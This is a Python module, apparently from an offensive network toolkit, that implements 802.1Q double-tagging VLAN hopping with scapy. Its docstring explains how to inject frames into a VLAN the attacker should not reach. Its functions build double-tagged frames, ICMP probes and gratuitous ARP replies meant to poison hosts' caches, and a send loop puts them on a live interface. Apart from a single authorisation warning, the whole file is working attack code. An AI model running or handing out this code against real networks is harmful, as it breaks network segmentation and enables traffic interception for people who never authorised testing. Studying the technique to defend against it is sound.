"""802.1Q VLAN hopping by double-tagging (QinQ).

An 802.1Q trunk carries one **native VLAN** untagged. A switch receiving a frame
on an access/native port in that VLAN pops a tag that matches the native VLAN as
it forwards onto the trunk. So if an attacker on the native VLAN sends a frame
with **two** tags -- outer = the native VLAN, inner = a target VLAN -- the first
switch strips the outer (native) tag and forwards the still-inner-tagged frame
across the trunk; the second switch delivers it into the **target VLAN**, which
the attacker was never supposed to reach. VLAN segmentation broken with a crafted
frame.

The catch is it is **one-way**: the inner tag only survives the first hop, and a
reply from the target VLAN has no tagged path back. So this is an *injection*
primitive, not a session -- you push something into the far VLAN:

* an **ICMP echo** (classic proof the frame crossed -- observed on a victim), or
* a **gratuitous ARP** to poison a host's cache in a VLAN you can't route to.

Either chains into the rest of Routopsy: a forged routing packet or an ARP
poisoning can be delivered one-way into an isolated VLAN's segment.

The wire builders here are pure (no sockets), so they unit-test without a live
interface; the send loop is the only part that touches the NIC.

WARNING: only hop VLANs on networks you are authorised to test.
"""

from scapy.all import Ether, Dot1Q, IP, ICMP, ARP, sendp

# Preconditions worth stating in one place:
#   * the attacker must sit on the trunk's NATIVE VLAN (outer tag == native), and
#   * the inner tag must be a VLAN actually trunked to the target switch.
# If the native VLAN is unused (best practice) or the attacker port is not on it,
# the outer tag is not popped and the frame never reaches the target VLAN.


def build_double_tagged(payload, native_vlan, target_vlan, src_mac,
                        dst_mac='ff:ff:ff:ff:ff:ff'):
    """Wrap ``payload`` in outer(native) + inner(target) 802.1Q tags.

    The outer tag matches the trunk's native VLAN so the first switch pops it; the
    inner tag steers the frame into ``target_vlan`` on the far switch. ``dst_mac``
    defaults to broadcast so the far switch floods it throughout the target VLAN
    (no need to know a victim's MAC, which we could not ARP for anyway).
    """
    return (Ether(src=src_mac, dst=dst_mac) /
            Dot1Q(vlan=native_vlan) /
            Dot1Q(vlan=target_vlan) /
            payload)


def icmp_probe(src_ip, dst_ip):
    """An ICMP echo request -- the classic 'did my frame reach the far VLAN?'."""
    return IP(src=src_ip, dst=dst_ip) / ICMP()


def gratuitous_arp(claim_ip, attacker_mac, target_ip=None, target_mac='ff:ff:ff:ff:ff:ff'):
    """A gratuitous/unsolicited ARP reply announcing ``claim_ip`` at our MAC.

    Delivered into the target VLAN, this poisons hosts there into sending
    ``claim_ip``'s traffic toward ``attacker_mac`` -- an ARP attack reaching a
    VLAN the attacker cannot route to. ``target_ip`` (if given) directs the reply
    at one victim; otherwise it is broadcast.
    """
    return ARP(op=2, psrc=claim_ip, hwsrc=attacker_mac,
               pdst=target_ip or claim_ip, hwdst=target_mac)


def hop(interface, src_mac, native_vlan, target_vlan, payload,
        dst_mac='ff:ff:ff:ff:ff:ff', count=5, interval=0.5, progress=None):
    """Send ``count`` double-tagged frames carrying ``payload`` into target_vlan."""
    import time
    frame = build_double_tagged(payload, native_vlan, target_vlan, src_mac, dst_mac)
    for i in range(count):
        sendp(frame, iface=interface, verbose=0)
        if progress:
            progress(i + 1, count)
        if i + 1 < count:
            time.sleep(interval)
    return frame


def describe_tags(frame):
    """Return the list of 802.1Q VLAN ids stacked on ``frame`` (outer-first).

    Pure helper for tests / verification -- confirms a frame really is
    double-tagged and in the expected order.
    """
    vlans = []
    layer = frame
    while Dot1Q in layer:
        d = layer[Dot1Q]
        vlans.append(d.vlan)
        layer = d.payload
    return vlans
